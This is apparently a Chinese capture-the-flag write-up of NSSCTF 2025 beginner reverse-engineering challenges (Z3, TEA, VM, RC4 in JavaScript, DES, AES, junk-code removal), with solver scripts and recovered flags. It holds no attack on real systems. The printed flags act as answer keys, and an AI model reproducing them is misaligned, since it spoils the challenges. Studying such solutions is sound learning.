    if (y, x) == (end_y, end_x):
        path_found = path
        found = True
        break
    for dy, dx, char in directions:
        ny, nx = y + dy, x + dx
        if 0 <= ny < 10 and 0 <= nx < 10 and maze[ny][nx] == 1 and (ny, nx) not in visited:
            new_visited = visited.copy()
            new_visited.add((ny, nx))
            queue.append((ny, nx, path + char, new_visited))

print(path_found)
```

都一样其实

![](./images/513.webp)

flag:NSSCTF{d9cce3801cfe941ee6e9f745e8799db0}

## NSSCTF2025入门题目-Z3

![](./images/514.webp)

![](./images/515.webp)

直接看main函数

![](./images/516.webp)

这个怕就是我们要算的方程式了吧。。让用&&分割的每一段都是1才行啊

最后输入的通过一系列运算会作为这个cul（）函数的参数a1，这个a1是一个超大数组

其实意思就是我解出来的就是我的输入，然后这个输入就是flag

说要z3解，那就z3解，主要是写进去这个方程式整蛮麻烦

```
from z3 import *
v0, v1, v2, v3, v4, v5, v6, v7, v8, v9 = Ints('v0 v1 v2 v3 v4 v5 v6 v7 v8 v9')

s = Solver()

s.add(2*v7 + 8*v6 + 8*v5 + 2*v4 + 4*v3 + 5*v1 + 2*v0 + 6*v2 + v8 + 5*v9 == 3976)
s.add(v5 + 9*v3 + 7*v2 + 5*v1 + 3*v0 + 7*v4 + 4*v6 + 6*v7 + 8*v8 + 5*v9 == 5265)
s.add(7*v8 + 2*v6 + 6*v4 + 7*v3 + 7*v2 + 3*v1 + 8*v0 + 5*v5 + 4*v7 + 9*v9 == 5284)
s.add(7*v6 + 5*v5 + 6*v4 + 3*v3 + 9*v0 + 6*v1 + 4*v2 + 9*v7 + 8*v8 + 7*v9 == 5925)
s.add(7*v8 + 8*v6 + 6*v4 + v2 + 4*v1 + 3*v0 + 2*v3 + 5*v5 + 2*v7 + 3*v9 == 4048)
s.add(3*v8 + 9*v7 + 7*v6 + 4*v4 + 4*v3 + 5*v0 + 8*v1 + 6*v2 + 4*v5 + 7*v9 == 5072)
s.add(5*v7 + 2*v3 + 2*(v0 + v1) + 3*v2 + v4 + 7*v5 + 2*v6 + 3*v8 + 2*v9 == 2813)
s.add(3*v8 + 5*v7 + 7*v6 + 3*v5 + 7*v4 + 7*v1 + v0 + 7*v2 + 8*v3 + 6*v9 == 5004)
s.add(2*v8 + 5*v6 + 5*v5 + 5*v4 + 9*v3 + 5*v0 + 9*v1 + v2 + 5*v7 + v9 == 4490)
s.add(6*v8 + 7*v7 + 5*v6 + 6*v3 + 4*v1 + 6*v0 + 8*v2 + 6*v4 + 8*v5 + 7*v9 == 5936)

if s.check() == sat:
    m = s.model()
    result = [m[var].as_long() for var in [v0, v1, v2, v3, v4, v5, v6, v7, v8, v9]]
    print("答案是")
    for i, val in enumerate(result):
        print(f"a1[{i}] = {val}")
else:
    print("无解")
```

![](./images/517.webp)

马上就解出来了

这就是v6，也就是flag

我们去转一下进制

90519511511110811810111433

![](./images/518.webp)

Z3_solver!

然后这边一开始有这样子一步

![](./images/519.webp)

前边应该七位就是NSSCTF{

所以答案是NSSCTF{Z3_solver!}

## NSSCTF2025入门题目-Tea

![](./images/520.webp)

其实是没什么好说的，就是一个tea加密罢了

我们直接按脚本改数字即可

![](./images/521.webp)

看看加密逻辑，这边直接就写了tea_encrypt明目张胆啊

![](./images/522.webp)

写的还是蛮干净的

直接改即可

![](./images/523.webp)

这都直接放着了

![](./images/524.webp)

直接改好就成

![](./images/525.webp)

NSSCTF{Drink_a_cup_of_tea!!}

## NSSCTF2025入门题目-Vm~

![](./images/526.webp)

直接先定位主函数

![](./images/527.webp)

首先输入是22位长

然后每一位会分别按照下边的opcode_1进行分类

![](./images/528.webp)

正好22个

![](./images/529.webp)

分为四类后分别进行不同的操作，后边再和我下边的这个data_start比较

![](./images/530.webp)

我们需要一路以data_start逆推，得到flag

```
enc = [  0x67, 0x29, 0x29, 0x2A, 0x6D, 0x46, 0x01, 0x03, 0x17, 0x8E,
  0x78, 0x5A, 0x15, 0x53, 0x0C, 0x66, 0x7D, 0x46, 0x0C, 0xDA,
  0x3A, 0x07]
x = [1, 3, 3, 2, 1, 5, 3, 3, 2, 1, 1, 2, 3, 2, 3, 4, 1, 2, 3, 4, 1, 3]

for i in range(22):
    if(x[i]==1):
        enc[i] -= 25
    elif(x[i]==2):
        enc[i] +=25
    elif(x[i]==3):
        enc[i] ^= 0x7A
    elif(x[i]==4):
        enc[i] = enc[i]//2

for i in enc:
    print(chr(i), end='')
```

（这个是自己写的了喔）

![](./images/531.webp)

NSSCTF{y0u_solv3d_vm!}

## NSSCTF2025入门题目-JS太鼓达人

![](./images/532.webp)

太鼓达人，进去看看

![](./images/533.webp)

体验了一下至少内部不存在任何flag迹象，因为是网页游戏所以也用不了我们的ce修改

那只能先尝试看看源代码了

![](./images/534.webp)

在源代码最后可以看到有个js文件

![](./images/535.webp)

搜索flag关键词竟然能看到enc和key等内容，看来flag是加密存储的

![](./images/536.webp)

看得出来就是个rc4而已

多了个和0x7a异或的操作罢了

flag_xor = bytes(b ^ 0x7a for b in flag)

![](./images/537.webp)

key是Touhou

```
from Crypto.Cipher import ARC4
key = b"Touhou"
RC4 = ARC4.new(key)
enc = [0x82, 0x55, 0xdc, 0x7f, 0xfe, 0xde, 0x60, 0x80, 0x6e, 0xa3,
       0x2c, 0x15, 0x0d, 0xa2, 0xde, 0xd9, 0x6a, 0xbb, 0x28, 0xcc, 0x80]
enc = bytes(enc)

flag = RC4.decrypt(enc)
flag_xor = bytes(b ^ 0x7a for b in flag)

print(flag_xor)
```

![](./images/538.webp)

NSSCTF{Taiko_Master!}

## NSSCTF2025入门题目-DES

![](./images/539.webp)

搞不懂为什么最后几天还上题，很简单啊而且

![](./images/540.webp)

打开main函数一看，Des都写在脸上了

![](./images/541.png)

v16是密钥，v10是密文

因为DES本身就是个对称加密的算法

所以我们有key就可以直接解密了

![](./images/542.webp)

然后大概拼凑一下很容易得到flag是：NSSCTF{Bad_DES!}

![](./images/543.webp)

拿了三血

## NSSCTF2025入门题目-AES

![](./images/544.webp)

![](./images/545.webp)

main函数直接写了AES解密

这边审计代码后可以大致发现是在把加密后的v4和v6对比，所以其实v6就是密文，而密钥就是v5

但是这边v5和v6被硬编码为64位整数

我们考虑小端序存储，转换为字节序列

v5=48 61 72 75 6B 61 7A 65 53 75 6E 73 68 69 6E 65

v6=02 CA EA 0A 89 7B 27 95 55 80 93 10 C9 C9 B3 6A

![](./images/546.webp)

得到flag：NSSCTF{H4rd_AES}

## NSSCTF2025入门题目-花指令

![](./images/547.webp)

![](./images/548.webp)

导入pdb就直接导入啊？打开不就自动读取了吗

32位

![](./images/549.webp)

这甚至会标出来是花指令

![](./images/550.webp)

花就在这边，是个跳转陷阱，会调到个每意义的地方，我们直接nop掉

![](./images/551.webp)

![](./images/552.png)

第二朵花

![](./images/553.webp)

第四朵花

![](./images/554.webp)

第五朵花，callret组合

这边的花指令好就好在没了会有回显

![](./images/555.webp)

这边是第一部分，把这个和ciallo异或

不行我还是太差了reverse这块
